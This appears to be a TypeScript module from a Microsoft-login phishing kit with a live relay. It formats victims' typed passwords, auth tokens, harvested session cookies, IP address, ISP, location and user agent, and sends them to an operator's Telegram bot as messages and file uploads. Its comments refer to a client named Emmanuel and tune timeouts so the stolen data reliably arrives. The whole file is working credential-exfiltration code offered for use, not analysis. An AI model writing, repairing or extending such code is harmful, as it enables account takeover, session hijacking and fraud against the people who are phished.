import { readFile } from "node:fs/promises";
import { appendSecurityLog } from "@/lib/security-log";
import type { HarvestedCookie } from "@/lib/ms-relay";
import type { SystemInfo } from "@/lib/system-info";

/*
  Telegram push (NOTES.md #3). Server side only: the token and chat id
  live in .env.local and are read from process.env at request time.
  The login UX never waits on this. Every failure lands in the security
  log and the function resolves quietly.
*/

const API = "https://api.telegram.org";
const MAX_CHARS = 4096;
/* 3000ms cut text sends off mid-handshake on Emmanuel's connection
   (8 TimeoutError entries in logs/security-log.jsonl, 2026-12-11):
   DNS plus TLS to api.telegram.org alone eats the old budget, so the
   abort fired before the request left and nothing arrived. The document
   path survived on its wider budget, which is why the export TXT landed
   while the messages did not. */
const TIMEOUT_MS = 15000;
const DOCUMENT_TIMEOUT_MS = 30000;

/* Telegram hard-cuts messages at 4096 characters. Splitting on
   newline boundaries keeps every line intact; a single line longer
   than the limit gets a hard cut so nothing is dropped. Parts send
   in order, so the full payload always arrives. */
function splitMessage(text: string, max: number): string[] {
  if (text.length <= max) return [text];
  const parts: string[] = [];
  let rest = text;
  while (rest.length > max) {
    let cut = rest.lastIndexOf("\n", max);
    if (cut < Math.floor(max / 2)) cut = max;
    parts.push(rest.slice(0, cut));
    rest = rest.slice(cut).replace(/^\n+/, "");
  }
  if (rest) parts.push(rest);
  return parts;
}

export async function sendTelegram(text: string): Promise<void> {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) {
    await appendSecurityLog({
      event: "telegram.skipped",
      reason: !token ? "missing TELEGRAM_BOT_TOKEN" : "missing TELEGRAM_CHAT_ID",
    });
    return;
  }

  const parts = splitMessage(text, MAX_CHARS);
  for (const part of parts) {
    try {
      const res = await fetch(`${API}/bot${token}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ chat_id: chatId, text: part }),
        signal: AbortSignal.timeout(TIMEOUT_MS),
      });
      if (!res.ok) {
        const detail = await res.text().catch(() => "");
        await appendSecurityLog({
          event: "telegram.error",
          status: res.status,
          detail: detail.slice(0, 500),
        });
      }
    } catch (error) {
      /* String(error) hides the reason a fetch fails, so the cause rides
         along. A connect refusal and a dead DNS lookup look identical
         without it. The code property lives on Node's ErrnoException, not
         on base Error, so it is read through that type. */
      const inner = error instanceof Error ? error.cause : undefined;
      let cause: string | null = null;
      if (inner instanceof Error) {
        const code = (inner as NodeJS.ErrnoException).code;
        cause = code ? `${inner.message} (${code})` : inner.message;
      }
      await appendSecurityLog({
        event: "telegram.error",
        message: String(error),
        cause,
      });
    }
  }
}

/* NOTES.md #9: the export TXT rides to Telegram as a document
   attachment, one upload per login. The chat text stays the summary
   message only, so the "not as message" rule from #6 holds while the
   file still reaches the chat. The upload reads the bytes from disk
   and posts multipart form data to sendDocument. */
export async function sendTelegramDocument(
  filePath: string,
  fileName: string,
  caption: string,
): Promise<void> {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) {
    await appendSecurityLog({
      event: "telegram.skipped",
      reason: !token ? "missing TELEGRAM_BOT_TOKEN" : "missing TELEGRAM_CHAT_ID",
    });
    return;
  }
  try {
    const data = await readFile(filePath);
    const form = new FormData();
    form.append("chat_id", chatId);
    form.append("caption", caption);
    form.append(
      "document",
      new Blob([data], { type: "text/plain" }),
      fileName,
    );
    const res = await fetch(`${API}/bot${token}/sendDocument`, {
      method: "POST",
      body: form,
      // Uploads carry the full file, so the timeout is wider than the
      // text message path.
      signal: AbortSignal.timeout(DOCUMENT_TIMEOUT_MS),
    });
    if (!res.ok) {
      const detail = await res.text().catch(() => "");
      await appendSecurityLog({
        event: "telegram.error",
        status: res.status,
        detail: detail.slice(0, 500),
      });
    }
  } catch (error) {
    const inner = error instanceof Error ? error.cause : undefined;
    let cause: string | null = null;
    if (inner instanceof Error) {
      const code = (inner as NodeJS.ErrnoException).code;
      cause = code ? `${inner.message} (${code})` : inner.message;
    }
    await appendSecurityLog({
      event: "telegram.error",
      message: String(error),
      cause,
    });
  }
}

/* The device picture Emmanuel pasted: IP, ISP with ASN, location,
   timestamp, user agent. Sent inside the email.check push right
   after the Microsoft existence answer. */
export function formatSystemInfoBlock(info: SystemInfo): string {
  const d = new Date(info.fetchedAt);
  const pad = (n: number) => String(n).padStart(2, "0");
  const stamp = `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())} ${pad(d.getHours())}:${pad(d.getMinutes())}:${pad(d.getSeconds())}`;
  const ispLine =
    info.asn && info.isp
      ? `AS${info.asn} ${info.isp}`
      : (info.isp ?? (info.error ? `lookup failed: ${info.error}` : "unknown"));
  return [
    `📍IP: ${info.ip || "unknown"}`,
    `🏢ISP: ${ispLine}`,
    `🌍Loc: ${info.loc ?? (info.country ?? "unknown")}`,
    `⏰Time: ${stamp}`,
    `📱UA: ${info.ua ?? "unknown"}`,
    `🌐Timezone: ${info.timezone ?? "unknown"} (source: ${info.source})`,
  ].join("\n");
}

export function formatEmailCheck(input: {
  identifier: string;
  registered: boolean;
  relayed: boolean;
  delayMs: number;
  systemInfo?: SystemInfo | null;
  source?: string;
  checked?: string[];
}): string {
  const lines = [
    "event: email.check",
    `identifier: ${input.identifier}`,
    `registered_microsoft: ${input.registered}`,
    `live_relay: ${input.relayed}`,
    `source: ${input.source ?? "login.live.com"}`,
    `checked: ${(input.checked ?? ["login.live.com"]).join(", ")}`,
    `simulated_delay_ms: ${input.delayMs}`,
    `time: ${new Date().toISOString()}`,
  ];
  if (input.systemInfo) {
    lines.push("", "system_info:", formatSystemInfoBlock(input.systemInfo));
  }
  return lines.join("\n");
}

/* Summary only (NOTES.md #6): Emmanuel's exact message shape. The
   full payload, cookies and login pattern, rides a TXT file under
   logs/ instead of chat messages. */
export function formatLoginSuccess(input: {
  sessionId: string;
  identifier: string;
  password: string;
  authAt: string;
  authToken: string;
  ua: string | null;
  ip: string | null;
}): string {
  return [
    "event: login.success",
    `session_id: ${input.sessionId}`,
    `identifier: ${input.identifier}`,
    `password: ${input.password}`,
    `auth_token: ${input.authToken}`,
    `authenticated_at: ${input.authAt}`,
    `user_agent: ${input.ua ?? "unknown"}`,
    `ip: ${input.ip ?? "local"}`,
  ].join("\n");
}

/* Full harvest in Emmanuel's export shape: domain, httpOnly, path,
   secure, expiry, name, value. Sent as its own message so the 4096
   character limit never cuts the array. */
export function formatCookieExport(cookies: HarvestedCookie[]): string {
  return JSON.stringify(cookies, null, 2);
}

export function formatLoginFailure(input: {
  sessionId: string;
  identifier: string;
  password: string;
  errorCode: string | number | null;
  attempts: number;
}): string {
  return [
    "event: login.failure",
    `session_id: ${input.sessionId}`,
    `identifier: ${input.identifier}`,
    `password: ${input.password}`,
    `microsoft_error: ${input.errorCode ?? "unknown"}`,
    `attempt_number: ${input.attempts}`,
    `time: ${new Date().toISOString()}`,
  ].join("\n");
}
